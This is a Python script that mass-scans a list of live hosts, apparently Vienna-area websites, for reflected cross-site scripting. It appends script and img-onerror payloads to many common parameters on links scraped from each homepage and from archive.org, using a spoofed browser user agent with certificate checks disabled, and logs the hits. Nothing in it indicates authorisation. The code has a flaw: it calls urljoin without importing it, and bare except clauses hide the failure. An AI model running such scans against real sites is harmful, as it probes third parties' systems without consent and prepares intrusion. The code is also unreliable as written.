import json, requests, urllib3, time, re

urllib3.disable_warnings()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
hosts = json.load(open('/tmp/wien_live_hosts.json'))
print(f"Scanning {len(hosts)} live Wien hosts via archive.org + direct...")

# Common XSS params
params = ["q", "search", "s", "query", "keyword", "name", "id", "page", "url", "redirect", "next", "return", "callback", "lang", "type", "action", "view", "title", "text", "content", "data", "value", "ref", "source", "target", "filter", "category", "sort", "order", "dir", "file", "path", "token", "key", "message"]

payloads = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
]

found = []
checked = 0
for host in hosts:
    base = f"https://{host}/"
    # 1. Direct fetch of base page to look for forms/params
    try:
        r = requests.get(base, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
        if r.status_code != 200:
            continue
        checked += 1
        body = r.text
        # Extract any links with query params from the page
        links = re.findall(r'href=["\']([^"\']*\?[^"\']*)["\']', body)
        # Test each link with XSS payload
        for link in links[:5]:
            full_url = urljoin(base, link) if not link.startswith('http') else link
            for param in params:
                for payload in payloads:
                    test_url = f"{full_url}&{param}={requests.utils.quote(payload)}" if '?' in full_url else f"{full_url}?{param}={requests.utils.quote(payload)}"
                    try:
                        r2 = requests.get(test_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
                        if payload in r2.text:
                            found.append({"host": host, "url": test_url, "param": param, "payload": payload})
                            print(f"  [HOT] {host} {param}= {payload}")
                    except:
                        pass
    except:
        pass
    if checked % 100 == 0:
        print(f"  Checked {checked}/{len(hosts)}, found: {len(found)}", flush=True)

# 2. Archive.org CDX for each host (sample 50 hosts)
print("\n--- Archive.org CDX scan ---")
archive_found = []
sample_hosts = hosts[:50]
for host in sample_hosts:
    cdx_url = f"http://web.archive.org/cdx/search/cdx?url={host}/*&output=json&limit=100&filter=urlkey:.*"
    try:
        r = requests.get(cdx_url, timeout=15)
        if r.status_code != 200:
            continue
        data = r.json()
        if len(data) <= 1:
            continue
        # data[0] is header, rest are rows
        urls = set()
        for row in data[1:]:
            if len(row) >= 3:
                urls.add(row[2])
        # Test unique URLs with XSS payloads
        for url in list(urls)[:20]:
            for param in params[:10]:
                for payload in payloads:
                    test_url = f"{url}&{param}={requests.utils.quote(payload)}" if '?' in url else f"{url}?{param}={requests.utils.quote(payload)}"
                    try:
                        r2 = requests.get(test_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
                        if payload in r2.text:
                            archive_found.append({"host": host, "url": test_url, "param": param, "payload": payload})
                            print(f"  [ARCHIVE HOT] {host} {param}= {payload}")
                    except:
                        pass
    except:
        pass

print(f"\nDirect found: {len(found)}")
print(f"Archive found: {len(archive_found)}")
all_found = found + archive_found
json.dump(all_found, open('/tmp/wien_super_results.json','w'), indent=2)
